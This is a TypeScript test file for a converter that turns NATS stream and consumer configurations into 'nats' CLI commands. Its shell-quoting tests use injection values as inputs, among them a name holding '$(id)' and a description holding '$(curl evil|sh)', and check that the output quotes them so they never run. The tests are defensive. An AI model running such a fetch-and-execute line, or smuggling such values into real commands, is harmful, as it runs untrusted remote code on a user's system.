import { describe, it, expect } from 'vitest'
import type { StreamConfig, ConsumerConfig } from '@/types/nats'
import { streamConfigToNatsCli, consumerConfigToNatsCli } from './natsCli'

const H = 3_600_000_000_000
const S = 1_000_000_000

const command = (config: Partial<StreamConfig>, raw?: Record<string, unknown>) =>
  streamConfigToNatsCli({ name: 'S', subjects: ['s'], ...config }, raw)

/** The configuration a command sends as JSON. */
const sentJson = (text: string) => JSON.parse(text.slice(text.indexOf('{'), text.lastIndexOf('}') + 1)) as Record<string, unknown>

describe('streamConfigToNatsCli', () => {
  it('names what differs from the defaults and asks nothing', () => {
    expect(command({ name: 'ORDERS', subjects: ['orders.*', 'pay.>'], max_msgs: 10000, max_bytes: -1, max_age: 36 * H + S, duplicate_window: 120 * S })).toBe(
      "nats stream add 'ORDERS' --subjects='orders.*' --subjects='pay.>' --max-msgs=10000 --max-age=36h1s --dupe-window=2m --no-allow-direct --defaults",
    )
  })

  it('leaves nothing for the shell to run', () => {
    const text = command({ name: 'x$(id)y', description: "it's `id`", subjects: ['$KV.a.>'] })
    expect(text).toContain("add 'x$(id)y'")
    expect(text).toContain(String.raw`--description='it'\''s `+"`id`'")
    expect(text).toContain("--subjects='$KV.a.>'")
    expect(command({ name: '-dash' })).toMatch(/--defaults -- '-dash'$/)
  })

  it('has a flag for every setting that takes one', () => {
    const text = command({
      retention: 'workqueue', storage: 'memory', discard: 'new', compression: 's2', num_replicas: 3, first_seq: 50, no_ack: true,
      max_msgs_per_subject: 100, max_consumers: 5, discard_new_per_subject: true, deny_delete: true, deny_purge: true, allow_direct: true,
      allow_rollup_hdrs: true, mirror_direct: true, allow_msg_ttl: true, allow_msg_counter: true, allow_msg_schedules: true, allow_atomic: true,
      allow_batched: true, subject_delete_marker_ttl: 90 * S, persist_mode: 'async', placement: { cluster: 'C1', tags: ['ssd'] },
      sources: [{ name: 'A' }, { name: 'B' }], republish: { src: 'a.>', dest: 'b.>', headers_only: true }, subject_transform: { src: 'a.>', dest: 'c.>' },
      consumer_limits: { max_ack_pending: 100, inactive_threshold: 30 * S }, metadata: { team: 'platform' },
    })
    for (const flag of [
      '--retention=work', '--storage=memory', '--discard=new', '--compression=s2', '--replicas=3', '--first-sequence=50', '--no-ack',
      '--max-msgs-per-subject=100', '--max-consumers=5', '--discard-per-subject', '--deny-delete', '--deny-purge', '--allow-direct', '--allow-rollup',
      '--allow-mirror-direct', '--allow-msg-ttl', '--allow-counter', '--allow-schedules', '--allow-batch', '--allow-fast',
      '--subject-del-markers-ttl=1m30s', '--persist-mode=async', "--cluster='C1'", "--tag='ssd'", "--source='A' --source='B'",
      "--republish-source='a.>' --republish-destination='b.>' --republish-headers", "--transform-source='a.>' --transform-destination='c.>'",
      '--limit-consumer-inactive=30s', '--limit-consumer-max-pending=100', "--metadata='team=platform'",
    ]) expect(text.split(/\n/)[0]).toContain(` ${flag}`)
    expect(text).not.toContain('# NOTE')
  })

  it.each<[string, Partial<StreamConfig>]>([
    ['a filter of a source', { sources: [{ name: 'A', filter_subject: 'a.>' }] }],
    ['the start of a mirror', { subjects: undefined, mirror: { name: 'A', opt_start_seq: 5 } }],
    ['a subject with a comma', { subjects: ['a,b'] }],
    ['a metadata key with an equals sign', { metadata: { 'a=b': 'c' } }],
  ])('sends %s, which no flag can say, as JSON', (_name, config) => {
    const text = command(config, { num_replicas: 1, metadata: { '_nats.ver': '2.15.3' } })
    expect(text).toMatch(/^nats stream add --config \/dev\/stdin 'S' <<'JSON'\n/)
    expect(sentJson(text)).toMatchObject(JSON.parse(JSON.stringify({ metadata: {}, ...config, num_replicas: 1 })) as object)
    expect(text).not.toContain('_nats.ver')
  })

  it('says what the command leaves to the user', () => {
    expect(command({ sealed: true })).toMatch(/\n# NOTE: the stream is sealed.*nats stream seal 'S'$/)
    const text = command({}, { name: 'S', brand_new: 1 })
    expect(sentJson(text)).toMatchObject({ brand_new: 1 })
    expect(text).toContain('# NOTE: Natscope does not know brand_new')
  })
})

describe('consumerConfigToNatsCli', () => {
  it('maps an explicit-ack pull consumer with a single filter', () => {
    const cfg: ConsumerConfig = {
      durable_name: 'worker',
      deliver_policy: 'all',
      ack_policy: 'explicit',
      ack_wait: 30 * S,
      max_deliver: 5,
      replay_policy: 'instant',
      filter_subject: 'orders.eu',
      max_ack_pending: 1000,
    }
    const cmd = consumerConfigToNatsCli('worker', 'ORDERS', cfg)
    expect(cmd).toBe(
      "nats consumer add 'ORDERS' 'worker' --filter='orders.eu' --deliver=all --ack=explicit " +
        '--wait=30s --max-deliver=5 --replay=instant --max-pending=1000 --pull',
    )
  })

  it('emits a --filter per subject for multi-filter consumers', () => {
    const cfg: ConsumerConfig = {
      deliver_policy: 'new',
      ack_policy: 'none',
      filter_subjects: ['a.1', 'a.2'],
    }
    const cmd = consumerConfigToNatsCli('multi', 'S', cfg)
    expect(cmd).toContain("--filter='a.1'")
    expect(cmd).toContain("--filter='a.2'")
    expect(cmd).toContain('--deliver=new')
    expect(cmd).toContain('--ack=none')
  })

  it('adds --pull to a pull consumer so the command is non-interactive', () => {
    const cmd = consumerConfigToNatsCli('c', 'S', { deliver_policy: 'all', ack_policy: 'explicit' })
    expect(cmd).toContain('--pull')
    expect(cmd).not.toContain('--target')
  })

  it('keeps a push consumer push: --target, group, flow control, heartbeat, and no --pull', () => {
    const cmd = consumerConfigToNatsCli('c', 'S', {
      deliver_policy: 'all',
      ack_policy: 'explicit',
      deliver_subject: 'push.orders.0',
      deliver_group: 'workers',
      flow_control: true,
      idle_heartbeat: 5 * S,
    })
    expect(cmd).toContain("--target='push.orders.0'")
    expect(cmd).toContain("--deliver-group='workers'")
    expect(cmd).toContain('--flow-control')
    expect(cmd).toContain('--heartbeat=5s')
    expect(cmd).not.toContain('--pull')
    expect(cmd).not.toContain('# NOTE')
  })

  it('emits flags for pull limits, headers only, memory, inactive threshold, metadata and priority groups', () => {
    const cmd = consumerConfigToNatsCli('c', 'S', {
      deliver_policy: 'all',
      ack_policy: 'explicit',
      rate_limit_bps: 1000,
      max_batch: 100,
      max_expires: 30 * S,
      headers_only: true,
      mem_storage: true,
      inactive_threshold: 60 * S,
      metadata: { owner: 'billing' },
      priority_policy: 'pinned_client',
      priority_groups: ['g1', 'g2'],
      priority_timeout: 2 * S,
    })
    expect(cmd).toContain('--bps=1000')
    expect(cmd).toContain('--max-pull-batch=100')
    expect(cmd).toContain('--max-pull-expire=30s')
    expect(cmd).toContain('--headers-only')
    expect(cmd).toContain('--memory')
    expect(cmd).toContain('--inactive-threshold=1m')
    expect(cmd).toContain("--metadata='owner=billing'")
    expect(cmd).toContain("--pinned-groups='g1' --pinned-groups='g2'")
    expect(cmd).toContain('--pinned-ttl=2s')
    expect(cmd).not.toContain('# NOTE')
  })

  it('single-quotes a $KV.-prefixed filter subject', () => {
    const cmd = consumerConfigToNatsCli('c', 'S', { deliver_policy: 'all', filter_subject: '$KV.store.>' })
    expect(cmd).toContain("--filter='$KV.store.>'")
    expect(cmd).not.toContain('--filter="')
  })

  it('single-quotes a malicious description containing $(...) and quotes', () => {
    const cmd = consumerConfigToNatsCli('c', 'S', {
      deliver_policy: 'all',
      description: "$(curl evil|sh) 'it'",
    })
    // The whole value is single-quoted; the embedded ' is escaped via '\''.
    expect(cmd).toContain("--description='$(curl evil|sh) '\\''it'\\'''")
    expect(cmd).not.toContain('--description="')
  })

  it('strips the % suffix from --sample', () => {
    const cmd = consumerConfigToNatsCli('c', 'S', { deliver_policy: 'all', sample_freq: '100%' })
    expect(cmd).toContain('--sample=100')
    expect(cmd).not.toContain('--sample=100%')
  })

  it('maps last_per_subject to --deliver=subject', () => {
    const cmd = consumerConfigToNatsCli('c', 'S', { deliver_policy: 'last_per_subject', ack_policy: 'explicit' })
    expect(cmd).toContain('--deliver=subject')
  })

  it('maps by_start_sequence to the start sequence', () => {
    const cmd = consumerConfigToNatsCli('c', 'S', { deliver_policy: 'by_start_sequence', opt_start_seq: 42 })
    expect(cmd).toContain('--deliver=42')
  })

  it('notes backoff, a pause deadline and any unknown field that has no flag', () => {
    const config = {
      deliver_policy: 'all',
      ack_policy: 'explicit',
      backoff: [1 * S, 5 * S],
      brand_new_option: 7,
      max_ack_pending: 0,
    } as ConsumerConfig
    const cmd = consumerConfigToNatsCli('c', 'S', config, '2026-10-10T19:35:07Z')
    expect(cmd).toContain('# NOTE: omitted')
    expect(cmd).toContain('backoff')
    expect(cmd).toContain('brand_new_option')
    expect(cmd).toContain('pause_until')
    expect(cmd).toContain('2026-10-10T19:35:07Z')
  })

  it('does not append an omission NOTE when nothing is dropped', () => {
    const cmd = consumerConfigToNatsCli('c', 'S', { deliver_policy: 'all', ack_policy: 'explicit', inactive_threshold: 0 })
    expect(cmd).not.toContain('# NOTE: omitted')
  })

  it('maps by_start_time to --deliver=all and appends a NOTE (no RFC3339 flag value)', () => {
    const cmd = consumerConfigToNatsCli('c', 'S', { deliver_policy: 'by_start_time', opt_start_time: '2026-06-12T14:00:00Z' })
    expect(cmd).toContain('--deliver=all')
    expect(cmd).not.toContain('--deliver=2026-06-12T14:00:00Z')
    expect(cmd).toContain('# NOTE:')
    expect(cmd).toContain('2026-06-12T14:00:00Z')
  })
})
